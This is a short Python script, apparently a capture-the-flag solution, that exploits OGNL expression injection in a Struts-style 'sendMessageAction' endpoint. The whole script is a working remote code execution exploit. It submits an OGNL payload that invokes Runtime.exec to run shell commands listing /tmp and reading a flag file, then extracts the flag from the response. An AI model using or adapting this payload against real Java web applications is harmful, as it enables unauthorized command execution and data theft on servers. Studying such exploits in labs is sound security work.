import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# setMessage() evaluates OGNL (%{...}) with method execution allowed and static access on: run a command
ognl = ("%{new java.util.Scanner(@java.lang.Runtime@getRuntime().exec(new java.lang.String[]{'sh','-c','ls /tmp; cat /tmp/flag'})"
        ".getInputStream()).useDelimiter('\\\\A').next()}")
body = urllib.request.urlopen(base + '/sendMessageAction.action', urllib.parse.urlencode({'message': ognl}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: print(body[-500:]); sys.exit(1)
print(m.group(0))
